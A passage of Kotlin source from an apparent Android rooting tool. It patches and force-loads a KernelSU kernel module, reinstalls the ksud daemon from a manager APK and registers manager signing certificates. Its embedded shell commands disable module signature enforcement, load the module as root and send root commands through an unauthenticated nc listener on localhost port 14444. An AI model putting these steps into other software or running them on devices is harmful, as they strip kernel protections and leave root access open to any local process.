    fun patchKo(uapi: Int = 6): Result<KoPatchResult> = runCatching {
        val vermagic = deviceInfo().koVermagic
        val koSrc = "$DEV/${deviceInfo().koAsset}"
        val cmd = "$KO_PATCH $koSrc $KSU_FINAL $KS '$vermagic' $uapi"
        val r = rootExec(cmd)
        // ko_patch 的诊断写到 stderr，rootExec 按 io_uring socket 回传时可能并入 stdout，也可能留在 stderr。
        // 两边都带上，日志才能看到 uapi_patched=1 的实际结果。
        val out = listOf(r.stdout, r.stderr).filter { it.isNotBlank() }.joinToString("\n")
        if (r.exitCode != 0) throw IllegalStateException("ko_patch failed: ${out.ifBlank { r.stderr }}")
        // 输出形如：unresolved=1 commit_creds（多个符号用逗号分隔）
        val m = Regex("""(?m)^\s*unresolved=(\d+)\s*(.*)$""").find(out)
        val count = m?.groupValues?.get(1)?.toIntOrNull() ?: 0
        val names = m?.groupValues?.get(2)?.split(',')
            ?.map { it.trim() }?.filter { it.isNotEmpty() }.orEmpty()
        KoPatchResult(out, count, names)
    }

    /**
     * 加载 ko：关 panic、后台 insmod，并轮询确认模块进入 Live（而非卡在 Loading）。
     * 【坑 2026-12-23】AMM-AN00 实机出现 insmod 后 /proc/modules 停在 `Loading (OE+)`、
     * ko 未 Live → ksud 未完成安装、管理器显示「未安装」、su 全程 inaccessible。
     * 故这里最多轮询 12 秒等 Live；超时仍非 Live 时自动 dump insmod.out 与 dmesg 到日志，
     * 便于定位是 ksud 路径还是内核态残留问题。非 Live 不抛异常（提权已成功，避免误锁
     * flow_failed），但日志会明确标出 KO_NOT_LIVE 与诊断内容。
     */
    fun loadKo(managerUid: Int = 0, managerPkg: String = "me.weishu.kernelsu"): Result<String> = runCatching {
        lastKsuActive = false
        val cmd = """
            echo 0 > /proc/sys/kernel/panic_on_oops 2>/dev/null
            echo 0 > /proc/sys/kernel/hung_task_panic 2>/dev/null
            echo 0 > /sys/module/module/parameters/sig_enforce 2>/dev/null
            dmesg -c >/dev/null 2>&1
            INSMOD=/system/bin/insmod
            [ -x "${'$'}INSMOD" ] || INSMOD=insmod
            # 【2026-12-26】同一次开机重复叠跑会让 /proc/modules 引用计数变 2、su_compat 失效；
            # 已 Live 时只补跑用户态初始化，绝不重复 insmod。
            if ! grep -qi kernelsu /proc/modules; then
                # allow_shell=1：内核 __ksu_is_allow_uid_for_current 直接放行 uid 2000
                # （Shizuku/adb shell），免等 ksu_load_allow_list 的 init task_work 异步填充；
                # magic-v2 的 glk_step2.sh 同样带此参数。配合下面的 late-load/post-fs-data，
                # su_compat 可在 insmod 后数秒就绪，而不必等 2~5 分钟。
                (setsid "${'$'}INSMOD" $KSU_FINAL allow_shell=1 > $DEV/insmod.out 2>&1 &)
            else
                echo KSU_ALREADY_LIVE_SKIP_INSMOD > $DEV/insmod.out
            fi
            # 【2026-12-26】必须在这条 14444 root 命令里立即触发 ksud late-load + post-fs-data：
            # HAN Root 的 insmod 来自 u:r:ueventd:s0 shell，而 magic-v2 是 ksud late-load 自己加载 ko。
            # late-load 切到 init 挂载命名空间、重装 /data/adb/ksud、初始化 feature；
            # post-fs-data 补跑 apply_kernelsu_rules/sepolicy（实测 17:26 补跑后 17:28 su_compat 才生效）。
            # 【2026-12-28】条件轮询替代开头的盲等 sleep 2（快时 1~2s 即可继续）：
            # 轮询 /proc/modules 出现 kernelsu 且 /data/adb/ksud 可执行（0.2s 间隔、最多 4s）。
            # 【2026-12-29】late-load 保持后台异步；硬重启后 su_compat 的 /system/bin/su
            # 会指向上一开机残留的 /data/adb/ksud（stat 可见但 open/exec 报 ENOENT），
            # 此时 ksud late-load 从 u:r:ueventd:s0 域跑并不能重建 magic mount，
            # 需由下面的 repairSuCompat() 用管理器 APK 内的 libksud.so 原子重装 /data/adb/ksud。
            INSMOD_FAILED=0
            i=0
            while [ "${'$'}i" -lt 20 ]; do
                grep -qi kernelsu /proc/modules 2>/dev/null && [ -x /data/adb/ksud ] && break
                # insmod 拒载时立即退出等待：insmod.out 已经有错误文本，没必要空等满 4s/40s。
                if [ -s $DEV/insmod.out ] && grep -qiE 'failed to load|Unknown symbol|invalid module|No such file|version magic|Exec format' $DEV/insmod.out; then
                    INSMOD_FAILED=1
                    break
                fi
                sleep 0.2
                i=${'$'}((i+1))
            done
            # 立刻落盘一份 dmesg 快照。命令开头已 dmesg -c 清空旧日志，此刻环形缓冲区里
            # 只有本次 insmod 的输出；等 40s 后再抓会被 qcom_smp2p 等调试日志刷掉关键报错。
            dmesg > $DEV/insmod_dmesg.txt 2>/dev/null
            KSUD_LATELOAD_RC=99
            KSUD_POSTFS_RC=99
            if [ "${'$'}INSMOD_FAILED" = "0" ] && [ -x /data/adb/ksud ]; then
                # 【2027-01-01 回归回退】恢复 12-31 已长期稳定的异步后台写法：
                # 同步跑 ksud late-load/post-fs-data 会让 ZN daemon 在 u:r:ueventd:s0
                # 的 14444 root shell 上下文里启动，实测 zn-daemon64 进入
                # "accept failed with 13 (EACCES)" 死循环占满 CPU、logd 刷屏，
                # 进而 artd 服务起不来 → PackageManager 阻塞 609s → system_server
                # watchdog 重启（表现为 Root 成功后几分钟自动关机）。
                # 管理器刷新改由 7/7 的 restartRootManager + openRootManager 保证。
                (setsid /data/adb/ksud late-load > $DEV/han_ksu_lateload.out 2>&1 < /dev/null &)
                sleep 2
                (setsid /data/adb/ksud post-fs-data > $DEV/han_ksu_postfs.out 2>&1 < /dev/null &)
                echo "KSUD_LATELOAD=async KSUD_POSTFS=async"
            fi
        """.trimIndent()
        val r = rootExecLong(cmd, 45_000)
        // 【2026-12-26 根因】su_compat 只放行 .allowlist 中 allow_su=1 的 UID：
        // com.sunday.hanroot (uid 10332) 已授权，而 Shizuku 的 uid 2000 (com.android.shell)
        // allow_su=0，因此 execSafe("su -c id") 永远报 inaccessible，不能用来判断 su 就绪。
        // 必须走 App 自身 /system/bin/su（execLocalRoot）；模块状态仍读 /proc/modules，不依赖 14444。
        var mod = ""
        var suOut = ""
        var repaired = false
        var earlyInsmodFailure = ""
        val insmodFailureRe = Regex(
            "failed to load|Unknown symbol|invalid module|No such file|version magic|Exec format",
            RegexOption.IGNORE_CASE
        )
        for (i in 0 until 40) {
            Thread.sleep(1000)
            mod = execSafe("grep -i kernelsu /proc/modules 2>/dev/null", 5_000).trim()
            if (mod.contains("kernelsu") && mod.contains("Live")) {
                // 14444 守护偶发卡死时单次探测最多 3s，避免把 40s 窗口全耗在超时上
                val local = runCatching { execLocalRoot("id 2>&1", 3_000) }.getOrNull()
                suOut = if (local != null && (local.stdout + local.stderr).contains("uid=0"))
                    (local.stdout + local.stderr).trim()
                else
                    execSafe("su -c id 2>&1", 4_000).trim()
                if (suOut.contains("uid=0")) break
                // 第 4 秒仍拿不到 su：重装 su_compat 的 /data/adb/ksud 并补跑 late-load
                // 模块 Live 后若连续 3s 仍拿不到 su，就重装/提取一次 ksud 并补跑 late-load；
                // 用 i >= 3（而非 i == 3），避免模块加载慢于 3s 时永远错过修复窗口。
                if (i >= 3 && !repaired) {
                    repaired = true
                    val repairOut = repairSuCompat()
                    if (repairOut.isNotBlank()) logSink?.invoke("[6/7] $repairOut")
                }
            } else if (mod.isBlank()) {
                // 【2026-12-29 issue #5】insmod 拒载后不要空等到 40s：insmod.out 一出现失败文本
                // 就结束轮询，马上带上 rootExec 阶段已落盘的 dmesg 快照，避免关键报错被刷走。
                val probe = localOrRoot("cat $DEV/insmod.out 2>/dev/null").trim()
                if (probe.isNotEmpty() && insmodFailureRe.containsMatchIn(probe)) {
                    earlyInsmodFailure = probe
                    break
                }
            }
        }
        val suOk = suOut.contains("uid=0")
        lastLoadKoSuOk = suOk
        // 【2027-01-01】同步核验 KernelSU 管理器是否真正激活（等价于管理器首页「工作中」）：
        // ksu_check 以 managerUid 执行 KSU_IOCTL_GET_INFO，只有 version>0 且
        // KSU_GET_INFO_FLAG_MANAGER 置位才算越狱成功，避免 ko Live + su 通但管理器显示
        // 「未安装 / 点击安装」被当成成功。
        // ksu_check 仅作诊断：late-load 会 force-stop 管理器再拉起，窗口内 mgr_pid=-1 /
        // NO_DRIVER_FD 并不代表越狱失败。7/7 以 ko Live + SU_VERIFIED=1 + 同步 ksud 初始化
        // 为准，收尾时主动重启管理器刷新 [ksu_driver] fd。
        val ksuCheckOut = if (suOk && managerUid > 0) {
            rootExec("$DEV/ksu_check $managerUid $managerPkg 2>&1", 8_000)
                .let { (it.stdout + " " + it.stderr).trim() }
        } else {
            "KSU_DIAG_SKIPPED"
        }
        lastKsuActive = suOk
        if (!mod.contains("kernelsu") && !suOk) {
            // 旧代码这里只抛 r.stderr（后台启动命令的 stderr 恒为空），导致日志只剩
            // 「insmod 失败: 」毫无线索。必须把 insmod 自身输出和 dmesg 拒载原因带回来。
            val insmodOut = earlyInsmodFailure.ifBlank { localOrRoot("cat $DEV/insmod.out 2>/dev/null") }
            val dmesg = readInsmodDmesg()
            val detail = buildString {
                if (insmodOut.isNotBlank()) append(" INSMOD_OUT: ").append(insmodOut)
                if (dmesg.isNotBlank()) append(" DMESG: ").append(dmesg)
                if (isBlank()) append(' ').append((r.stderr + " " + r.stdout).trim().ifBlank { "模块未出现在 /proc/modules" })
            }
            throw IllegalStateException("insmod 失败:$detail")
        }
        if (!suOk && !mod.contains("Live")) {
            val insmodOut = localOrRoot("cat $DEV/insmod.out 2>/dev/null")
            val dmesg = readInsmodDmesg()
            return@runCatching buildString {
                append(mod).append('\n').append("KO_NOT_LIVE (模块停在 Loading，请完整重启后重试或附此诊断)")
                if (insmodOut.isNotBlank()) append('\n').append("INSMOD_OUT: ").append(insmodOut)
                if (dmesg.isNotBlank()) append('\n').append("DMESG: ").append(dmesg)
            }.trim()
        }
        if (!suOk) {
            val insmodOut = localOrRoot("cat $DEV/insmod.out 2>/dev/null")
            return@runCatching buildString {
                append(mod).append('\n')
                append("SU_VERIFIED=0 KO_LIVE_BUT_SU_NOT_READY (模块已 Live 但 40s 内 su 不可用，禁止切 Enforcing)")
                if (suOut.isNotBlank()) append('\n').append("Verify: ").append(suOut)
                if (insmodOut.isNotBlank()) append('\n').append("INSMOD_OUT: ").append(insmodOut)
            }.trim()
        }
        return@runCatching buildString {
            append(mod.ifBlank { "kernelsu (仅 su 通道可见)" })
            append('\n').append("SU_VERIFIED=1")
            if (suOut.isNotBlank()) append('\n').append("Verify: ").append(suOut)
            if (!mod.contains("Live")) append('\n').append("KO_PROC_NOT_LIVE_BUT_SU_OK (14444 通道可能已卡死，Root 已生效)")
            append('\n').append(ksuCheckOut)
        }.trim()
    }

    /** 需与 MainActivity.rootManagerPackages 保持同步；repairSuCompat 在 root shell 里按此顺序 pm path。 */
    private val KSU_MANAGER_PACKAGES = arrayOf(
        "me.yuki.fina", "me.yuki.fina.pr",
        "com.sukisu.nova", "com.sukisu.nova.pr",
        "com.sukisu.ultra", "com.sukisu.ultra.pr",
        "com.sukisu.bakasu", "com.bakasu.manager", "com.resukisu.manager",
        "me.weishu.kernelsu", "me.weishu.kernelsu.nova", "me.weishu.kernelsu.next",
        "com.rifsxd.ksunext"
    )

    /**
     * 直接用 PackageManager 解析已安装管理器 APK 路径（Manifest <queries> 已声明已知管理器包名），
     * 作为 root shell 里 `pm path` 的兜底：部分机型 ueventd 域下 pm 可能被 SELinux 拒绝/为空。
     */
    private fun resolveManagerApkPath(): Pair<String, String>? {
        val ctx = appCtx ?: return null
        val pm = ctx.packageManager
        for (pkg in KSU_MANAGER_PACKAGES) {
            val info = runCatching { pm.getPackageInfo(pkg, 0) }.getOrNull() ?: continue
            val path = info.applicationInfo?.sourceDir.orEmpty()
            if (path.isNotBlank()) return pkg to path
        }
        return null
    }

    /**
     * 修复 ksud 缺失 / 悬空导致的 su_compat 未就绪：KernelSU 把 /system/bin/su 重定向到
     * /data/adb/ksud，硬重启前安装的旧 inode 在 kernel magic mount 的 stat hook 里仍可见
     * （size/mtime 正常）但 open/exec 报 ENOENT；新装 SukiSU Nova 等管理器时则可能压根
     * 还没有 /data/adb/ksud。不同分支 APK 里的 ksud 可能是 libksud.so、libapd.so，或
     * 被 SukiSU Nova v3.0.0+ 随机命名为 libXXXXXXXXXX.so；这里会在 root shell 里定位
     * 管理器包，按固定名或“体积 >= 1MiB + userspace/ksud/src 特征”提取后原子重装
     * /data/adb/ksud，并补跑 late-load / post-fs-data。
     * 仅在 [6/7] 模块已 Live 但 su 连续 3s 不可用时执行一次，健康开机零开销。
     */
    private fun repairSuCompat(): String {
        val pkgs = KSU_MANAGER_PACKAGES.joinToString(" ") { "'$it'" }
        val resolved = resolveManagerApkPath()
        val seed = if (resolved != null)
            "MGR='${resolved.second.replace("'", "'\\''")}'; MGR_PKG='${resolved.first}'"
        else
            "MGR=\"\"; MGR_PKG=\"\""
        val cmd = """
            $seed
            if [ -z "${'$'}MGR" ]; then
                for pkg in $pkgs; do
                    p=${'$'}(pm path "${'$'}pkg" 2>/dev/null | head -1 | sed 's/^package://')
                    if [ -n "${'$'}p" ]; then MGR="${'$'}p"; MGR_PKG="${'$'}pkg"; break; fi
                done
            fi
            if [ -z "${'$'}MGR" ]; then
                for pkg in ${'$'}(pm list packages 2>/dev/null | sed 's/^package://' | grep -iE 'kernelsu|sukisu|bakasu|resukisu|ksunext|finasu|me\.yuki\.fina|\.ksu'); do
                    p=${'$'}(pm path "${'$'}pkg" 2>/dev/null | head -1 | sed 's/^package://')
                    if [ -n "${'$'}p" ]; then MGR="${'$'}p"; MGR_PKG="${'$'}pkg"; break; fi
                done
            fi
            echo "SU_COMPAT_MANAGER=${'$'}{MGR_PKG:-none}"
            SO=""
            if [ -n "${'$'}MGR" ]; then
                # 固定名优先（KernelSU / KernelSU-Next / BakaSU / 旧版 SukiSU）
                for abi in arm64-v8a arm64; do
                    for name in libksud.so libapd.so; do
                        if unzip -l "${'$'}MGR" 2>/dev/null | grep -q "lib/${'$'}abi/${'$'}name${'$'}"; then
                            SO="lib/${'$'}abi/${'$'}name"
                            break 2
                        fi
                    done
                done
                # SukiSU Nova v3.0.0+ 把 ksud 随机命名为 libXXXXXXXXXX.so：按
                # “体积 >= 1MiB” + 源码路径特征 userspace/ksud/src 找出真正的守护二进制，
                # 避免误取几十 KB 的 JNI 桥（libkernelsu.so / libadbroot.so 等）。
                if [ -z "${'$'}SO" ]; then
                    CANDS=${'$'}(unzip -l "${'$'}MGR" 2>/dev/null | awk '${'$'}1 >= 1048576 && ${'$'}NF ~ /^lib\/arm64(-v8a)?\/lib.*\.so${'$'}/ {print ${'$'}1, ${'$'}NF}' | sort -rn | awk '{print ${'$'}2}')
                    for e in ${'$'}CANDS; do
                        if unzip -p "${'$'}MGR" "${'$'}e" 2>/dev/null | grep -q 'userspace/ksud/src'; then
                            SO="${'$'}e"
                            break
                        fi
                    done
                    if [ -z "${'$'}SO" ]; then
                        SO=${'$'}(echo "${'$'}CANDS" | head -1)
                    fi
                fi
            fi
            echo "SU_COMPAT_KSUD_ENTRY=${'$'}{SO:-none}"
            if [ -n "${'$'}MGR" ] && [ -n "${'$'}SO" ]; then
                unzip -p "${'$'}MGR" "${'$'}SO" > /data/adb/ksud.hannew 2>/dev/null
                if [ -s /data/adb/ksud.hannew ]; then
                    chmod 755 /data/adb/ksud.hannew
                    chown 0:0 /data/adb/ksud.hannew
                    restorecon /data/adb/ksud.hannew 2>/dev/null
                    mv -f /data/adb/ksud.hannew /data/adb/ksud
                    echo "SU_COMPAT_REINSTALL size=${'$'}(stat -c %s /data/adb/ksud 2>/dev/null)"
                else
                    rm -f /data/adb/ksud.hannew
                    echo SU_COMPAT_REINSTALL_EXTRACT_FAIL
                fi
            elif [ -z "${'$'}MGR" ]; then
                echo SU_COMPAT_REINSTALL_NO_MANAGER
            else
                echo SU_COMPAT_REINSTALL_NO_KSUD_IN_MANAGER
            fi
            if [ -x /data/adb/ksud ]; then
                (setsid /data/adb/ksud late-load > $DEV/han_ksu_lateload.out 2>&1 < /dev/null &)
                sleep 1
                (setsid /data/adb/ksud post-fs-data > $DEV/han_ksu_postfs.out 2>&1 < /dev/null &)
            fi
        """.trimIndent()
        return runCatching {
            val r = rootExec(cmd, 12_000)
            (r.stdout + " " + r.stderr).trim()
        }.getOrDefault("SU_COMPAT_REINSTALL_FAILED").ifBlank { "SU_COMPAT_REINSTALL_DONE" }
    }

    /**
     * 【2027-01-02】[6/7] 成功后主动校验 /data/adb/ksud 与本次所选管理器是否匹配：
     * 不能只比 UAPI 数字——AMM-AN00 15:12 实测管理器为 SukiSU Nova 35189-7 (UAPI7)，
     * 而 /data/adb/ksud 是 `ksud 3.3.2 (uapi: 7)`（KernelSU 官方分支），UAPI 同为 7 却
     * 分支完全不同，导致管理器仍「未安装」。
     * 同时校验：
     *  1) uapi 与 expectedUapi 一致；
     *  2) ksud 版本分支与管理器族群一致（SukiSU/Nova/BakaSU/ReSukiSU → 3.0.x/4.x，
     *     官方 KernelSU 3.3.x → 3.3.x，KernelSU-Next 3.4.x → 3.3.x/3.4.x）。
     * 不匹配（或解析不出 / ksud 缺失）就调用 repairSuCompat() 用本次管理器 APK 内的 ksud
     * 原子重装并补跑 late-load / post-fs-data，把注册权交还给本次管理器。
     */
    /**
     * 从管理器 APK 的 v2 签名块提取首个签名证书的 DER 长度与 SHA-256，
     * 与内核 apk_sign.c 的 check_v2_signature 完全一致（dynamic manager 注册参数）。
     */
    private fun apkV2Cert(apkPath: String): Pair<Int, String>? = runCatching {
        val data = java.io.File(apkPath).readBytes()
        val n = data.size
        fun u16(o: Int) = (data[o].toInt() and 0xff) or ((data[o + 1].toInt() and 0xff) shl 8)
        fun u32(o: Int) = (data[o].toLong() and 0xff) or
            ((data[o + 1].toLong() and 0xff) shl 8) or
            ((data[o + 2].toLong() and 0xff) shl 16) or
            ((data[o + 3].toLong() and 0xff) shl 24)
        fun u64(o: Int): Long {
            var r = 0L
            for (i in 7 downTo 0) r = (r shl 8) or (data[o + i].toLong() and 0xff)
            return r
        }
        fun lp32(pos: Int, end: Int): Pair<Int, Int> {
            val len = u32(pos).toInt()
            require(len > 0 && pos + 4 + len <= end) { "lp32 out of range" }
            return (pos + 4) to (pos + 4 + len)
        }
        // 从尾部找 EOCD（最多 65557 字节）
        var eocd = -1
        val limit = maxOf(0, n - 65557)
        for (i in 0..65535) {
            val pos = n - i - 22
            if (pos < limit) break
            if (u32(pos) == 0x06054b50L && u16(pos + 20) == i) { eocd = pos; break }
        }
        require(eocd >= 0) { "EOCD not found" }
        val cdSize = u32(eocd + 12)
        val cdOff = u32(eocd + 16)
        require(cdOff >= 36 && cdSize > 0 && cdOff + cdSize <= n.toLong()) { "bad CD" }
        val pairsEnd = cdOff.toInt() - 0x18
        val sizeOfBlock = u64(pairsEnd)
        val magic = String(data, pairsEnd + 8, 16, Charsets.US_ASCII)
        require(magic == "APK Sig Block 42") { "no signing block" }
        val blockStart = (cdOff - sizeOfBlock - 8).toInt()
        require(blockStart >= 0 && u64(blockStart) == sizeOfBlock) { "bad block" }
        var pos = blockStart + 8
        var v2Start = -1
        var v2End = -1
        while (pos + 24 <= pairsEnd) {
            val pairLen = u64(pos)
            val id = u32(pos + 8)
            val valueStart = pos + 12
            val valueEnd = valueStart + pairLen.toInt() - 4
            require(pairLen >= 4 && valueEnd <= pairsEnd) { "bad pair" }
            if (id == 0x7109871aL) { v2Start = valueStart; v2End = valueEnd; break }
            pos = valueEnd
        }
        require(v2Start >= 0) { "no v2 block" }
        var (s, seqEnd) = lp32(v2Start, v2End)
        var (_, signerEnd) = lp32(s, seqEnd)
        var (_, sdEnd) = lp32(s, signerEnd)
        var (_, dgEnd) = lp32(s, sdEnd)   // digests_end
        // apk_sign.c: 从 digests_end 处再读 certificates 序列长度前缀
        val (certPos, _) = lp32(dgEnd, sdEnd)
        val certSize = u32(certPos).toInt()
        require(certSize in 1..8192 && certPos + 4 + certSize <= n) { "bad cert" }
        val digest = java.security.MessageDigest.getInstance("SHA-256")
            .digest(data.copyOfRange(certPos + 4, certPos + 4 + certSize))
        certSize to digest.joinToString("") { "%02x".format(it) }
    }.getOrNull()

    /**
     * 【2027-01-02】动态管理器注册：ko 内置签名哈希只能覆盖官方签名，
     * 第三方主题/重签名版（如用户称“未装其他 ksu”却出现 nova 未安装）证书不在内置表。
     * 与其每个版本/每个签名都重编 ko 加白名单，不如每次提权后按当前已安装管理器 APK
     * 的 v2 证书实时调用 `ksud manager add` + `set-enabled true`（内核 dynamic_manager
     * 已编入全部内置 ko，重启后动态表清空，所以每轮提权自动重注册）。
     */
    fun ensureDynamicManagerRegistered(managerPkg: String, managerUid: Int = -1): String {
        val explicit = runCatching {
            appCtx?.packageManager?.getPackageInfo(managerPkg, 0)?.applicationInfo?.sourceDir
        }.getOrNull()
        val resolved = if (!explicit.isNullOrBlank()) managerPkg to explicit
        else resolveManagerApkPath() ?: return "DYNAMIC_MGR_SKIP_NO_APK"
        val pkg = resolved.first
        // FinaSU (LyraVoid/FinaSU, me.yuki.fina) 用独立的 `ksud dynamic` 子命令，
        // 不支持 SukiSU/KernelSU 的 `ksud manager set-enabled/add`。
        // `dynamic set-uid <uid>` 一步完成 APK v2 证书提取、签名注册、appid 授权与内核回放。
        if (pkg == "me.yuki.fina" || pkg == "me.yuki.fina.pr" || pkg.contains("finasu")) {
            val uid = if (managerUid > 0) managerUid else runCatching {
                appCtx?.packageManager?.getPackageInfo(pkg, 0)?.applicationInfo?.uid ?: -1
            }.getOrDefault(-1)
            if (uid <= 0) return "DYNAMIC_MGR_FINASU_SKIP_NO_UID pkg=$pkg"
            val r = rootExec("/data/adb/ksud dynamic set-uid $uid 2>&1", 12_000)
            val out = (r.stdout + " " + r.stderr).trim().take(400)
            return "DYNAMIC_MGR_FINASU_SETUID pkg=$pkg uid=$uid out=${out.ifBlank { "ok" }}"
        }
        val cert = apkV2Cert(resolved.second)
            ?: return "DYNAMIC_MGR_SKIP_CERT_PARSE_FAIL pkg=$pkg"
        val cmd = "/data/adb/ksud manager set-enabled true 2>&1; " +
            "/data/adb/ksud manager add '$pkg' ${cert.first} ${cert.second} 2>&1"
        val r = rootExec(cmd, 8_000)
        val out = (r.stdout + " " + r.stderr).trim().take(300)
        return "DYNAMIC_MGR_REGISTER pkg=$pkg cert_size=${cert.first} " +
            "sha256=${cert.second} out=${out.ifBlank { "ok" }}"
    }

    fun ensureKsudMatchesManager(expectedUapi: Int, managerPkg: String): String {
        if (expectedUapi !in 4..7) return "KSUD_UAPI_CHECK_SKIPPED (expectedUapi=$expectedUapi)"
        val ver = runCatching {
            val r = rootExec("/data/adb/ksud --version 2>&1", 6_000)
            (r.stdout + " " + r.stderr).trim()
        }.getOrDefault("")
        val actual = Regex("uapi\\s*[:=]?\\s*(\\d)", RegexOption.IGNORE_CASE)
            .find(ver)?.groupValues?.getOrNull(1)?.toIntOrNull()
        val verNum = Regex("ksud\\s+(\\d+)\\.(\\d+)", RegexOption.IGNORE_CASE)
            .find(ver)?.let { "${it.groupValues[1]}.${it.groupValues[2]}" }
        val p = managerPkg.lowercase()
        val isFina = p == "me.yuki.fina" || p == "me.yuki.fina.pr" || p.contains("finasu")
        val branchOk = when {
            isFina -> {
                // FinaSU 的 ksud --version 输出 "<git describe> (uapi: 7)"，无 "ksud " 前缀；
                // 且独有 `dynamic` 子命令（官方 KernelSU / SukiSU 的 ksud 不识别）。
                val dyn = runCatching { rootExec("/data/adb/ksud dynamic list 2>&1", 6_000) }
                    .getOrNull()?.let { (it.stdout + " " + it.stderr) }.orEmpty()
                val unrecognized = dyn.contains("unrecognized subcommand", true) ||
                    dyn.contains("unknown subcommand", true)
                val looksFina = !ver.trim().startsWith("ksud ", ignoreCase = true) && !unrecognized &&
                    (dyn.contains("signs", true) || dyn.contains("uids", true) ||
                        dyn.contains("{}") || dyn.contains("[]"))
                looksFina
            }
            p.contains("sukisu") || p.contains("bakasu") || p.contains("resukisu") ->
                verNum == null || verNum == "3.0" || verNum.startsWith("4.")
            p.contains("ksunext") -> verNum == null || verNum == "3.3" || verNum == "3.4"
            else -> verNum == null || verNum == "3.3" || verNum == "3.2"
        }
        return if (actual == expectedUapi && branchOk) {
            "KSUD_MANAGER_MATCH uapi=$actual branch=${verNum ?: "?"} ver=${ver.take(100)}"
        } else {
            val reason = if (actual != expectedUapi)
                "uapi expected=$expectedUapi actual=${actual ?: "none"}"
            else
                "branch mismatch (${verNum ?: "?"} for $managerPkg)"
            val repair = repairSuCompat()
            "KSUD_MANAGER_MISMATCH $reason ver=${ver.take(100)}\n$repair"
        }
    }

    /** 第 6 步 loadKo 是否实测拿到 su uid=0；未拿到绝不把界面标成「已 Root」。 */
    @Volatile
    var lastLoadKoSuOk: Boolean = false
        private set

    /**
     * 第 6 步是否实测「KernelSU 管理器已激活」（KSU_IOCTL_GET_INFO 以管理器 uid
     * 调用时 version>0 且 KSU_GET_INFO_FLAG_MANAGER 置位，等价于管理器首页「工作中」）。
     * 只有它为 true 才允许 [7/7] 标记 Root 成功并自动跳转管理器，避免 ko Live + su 通
     * 但管理器仍显示「未安装 / 点击安装」被误报成功。
     */
    @Volatile
    var lastKsuActive: Boolean = false
        private set

    /**
     * 重启 KSU 管理器，使其从新加载的 ko 拿到 [ksu_driver] fd 并刷新首页「工作中」状态。
     * 只做 force-stop，启动交由 App 侧 openRootManager() 的 LaunchIntent 完成；
     * 不用 monkey（荣耀 Android 15 上输出 bash arg: 且启动行为不可控，实测跳转黑屏）。
     */
    fun restartRootManager(pkg: String) {
        if (pkg.isBlank()) return
        runCatching {
            execSu("am force-stop $pkg", 10_000)
        }
    }

    /**
     * 读取 insmod 失败现场的 dmesg。优先用 rootExec 阶段立刻落盘的快照
     * （dmesg -c 之后只有本次加载输出），快照不可用时再退回实时 dmesg。
     * 过滤 qcom_smp2p / sleepstate 调试刷屏；不再使用宽松的 BUG/version 关键字
     * （grep -i 下 BUG 会命中 debug，version 会命中各种无关日志）。
     */
    private fun readInsmodDmesg(): String {
        val filter = "grep -iE 'kernelsu|insmod|Unknown symbol|no symbol version|module verification|module_layout|vermagic|relocation|Oops|Unable to handle|Internal error|Call trace' | grep -viE 'smp2p|sleepstate' | tail -40"
        val snapshot = localOrRoot("cat $DEV/insmod_dmesg.txt 2>/dev/null | $filter").trim()
        if (snapshot.isNotBlank()) return snapshot
        return localOrRoot("dmesg 2>/dev/null | $filter").trim()
    }

    /** 诊断命令优先本地 shizuku shell，读不到再退回 14444（insmod 后 14444 可能卡死）。 */
    private fun localOrRoot(cmd: String): String {
        val local = execSafe(cmd, 8_000).trim()
        if (local.isNotBlank()) return local
        return runCatching { rootExec(cmd, 8_000).stdout.trim() }.getOrDefault("")
    }

    /** 通过 14444 root shell 执行（提权成功后监听） */
    /**
     * 【2026-12-26】优先走内置 han_su（直连 14444，读到 __HAN_SU_RC__ 立即返回），
     * 不再用裸 `printf | nc` 空等服务端关流（clearWatchdog 每次白卡 10s）。
     * 仅在 han_su 暂不可用时回退 `nc -q 1 -w 2`，仍保持确定上界。
     */
    private fun rootExec(cmd: String, timeoutMs: Int = 60_000): ExecResult {
        if (System.currentTimeMillis() >= hanSuUnavailableUntil) {
            val viaHanSu = runCatching {
                execIndependentSu(cmd, minOf(timeoutMs, 12_000))
            }.getOrNull()
            if (viaHanSu != null && !execDenied(viaHanSu)) return viaHanSu
        }
        val script = "printf '%s\\n' '${cmd.replace("'", "'\\''")}' | nc -q 1 -w 2 127.0.0.1 14444"
        return exec(script, minOf(timeoutMs, 5_000))
    }

    /**
     * [6/7] 同步等待 ksud late-load / post-fs-data 的专用通道：
     * 上限对齐 han_su.c 的 RECV_TIMEOUT_SEC=45，不影响其它沿用 rootExec(12s) 上限的调用。
     */
    private fun rootExecLong(cmd: String, timeoutMs: Int): ExecResult {
        val viaHanSu = runCatching {
            execIndependentSu(cmd, minOf(timeoutMs, 45_000))
        }.getOrNull()
        if (viaHanSu != null && !execDenied(viaHanSu)) return viaHanSu
        val script = "printf '%s\\n' '${cmd.replace("'", "'\\''")}' | nc -q 1 -w 2 127.0.0.1 14444"
        return exec(script, minOf(timeoutMs, 5_000))
    }

    /**
     * Shizuku 13.x 把 newProcess 改为 private（16KB 页面安全加固），用反射调用。
     * 该方法在 Shizuku 进程内 fork shell（uid 2000），正是本提权链需要的上下文。
     */
    private fun shizukuNewProcess(cmd: Array<String>): Process {
        val m = Shizuku::class.java.getDeclaredMethod(
            "newProcess",
            Array<String>::class.java, Array<String>::class.java, String::class.java
        )
        m.isAccessible = true
        return m.invoke(null, cmd, null, null) as Process
    }

    /** 通过 Shizuku 执行命令（uid 2000），带超时 */
    private fun exec(cmd: String, timeoutMs: Int = 30_000, log: Boolean = true): ExecResult {
        val p: Process = shizukuNewProcess(arrayOf("sh", "-c", cmd))
        val stdout = StringBuilder(); val stderr = StringBuilder()
        val t1 = Thread { BufferedReader(InputStreamReader(p.inputStream)).forEachLine { stdout.appendLine(it) } }
        val t2 = Thread { BufferedReader(InputStreamReader(p.errorStream)).forEachLine { stderr.appendLine(it) } }
        t1.isDaemon = true; t2.isDaemon = true
        t1.start(); t2.start()
        // Shizuku 的远程 Process 不支持 waitFor(timeout, unit)，会抛 "process hasn't exited"；
        // 且主线程直接 waitFor() 在 framework/zygote 重启窗口可能永久阻塞（2026-12-23 LSP 修复卡死根因）。
        // 用守护线程等待 + 主线程 join 带上限，超时强杀并返回，保证任何命令都有确定上界。
        var code = -1
        val waiter = Thread {
            try { code = p.waitFor() } catch (_: Throwable) {}
        }
        waiter.isDaemon = true
        waiter.start()
        waiter.join(timeoutMs.toLong())
        if (waiter.isAlive) {
            try { p.destroyForcibly() } catch (_: Throwable) {}
            waiter.join(1000)
        }
        t1.join(1000); t2.join(1000)
        val result = ExecResult(code, stdout.toString(), stderr.toString())
        if (log) logExec(cmd, result, "shizuku")
